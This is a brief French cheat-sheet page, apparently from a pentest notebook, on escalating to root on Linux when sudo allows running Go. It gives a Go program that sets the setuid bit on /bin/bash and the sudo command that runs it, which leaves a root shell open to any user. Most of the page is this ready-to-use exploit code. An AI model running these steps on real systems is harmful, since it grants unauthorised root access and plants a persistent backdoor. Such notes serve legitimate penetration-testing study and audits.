---
icon: terminal
---

# Sudo (Go) - Élévation de privilèges Linux

**Recherche des droits sudoers :**

```bash
sudo -l
```

Possibilité d'exécuter Go en tant que root:

<figure><img src="../../.gitbook/assets/image (1755).png" alt=""><figcaption></figcaption></figure>

**Création du fichier root.go :**

* Déplacement vers le répertoire système `/tmp` et création d'un fichier `root.go` avec le code suivant en contenu :

```go
package main

import (
    "log"
    "os/exec"
)

func main() {
	cmd := exec.Command("chmod", "u+s", "/bin/bash")

	err := cmd.Run()
	
	if err != nil {
		log.Fatal(err)
	}
}
```

**Exécution du fichier root.go avec Go :**

* Utilisation de Go pour exécuter le fichier `root.go`, qui modifie les permissions de `/bin/bash` pour permettre à n'importe quel utilisateur de l'exécuter avec les privilèges de l'utilisateur root.

```bash
sudo /usr/local/go/bin/go run root.go
```

<figure><img src="../../.gitbook/assets/image (1756).png" alt=""><figcaption></figcaption></figure>
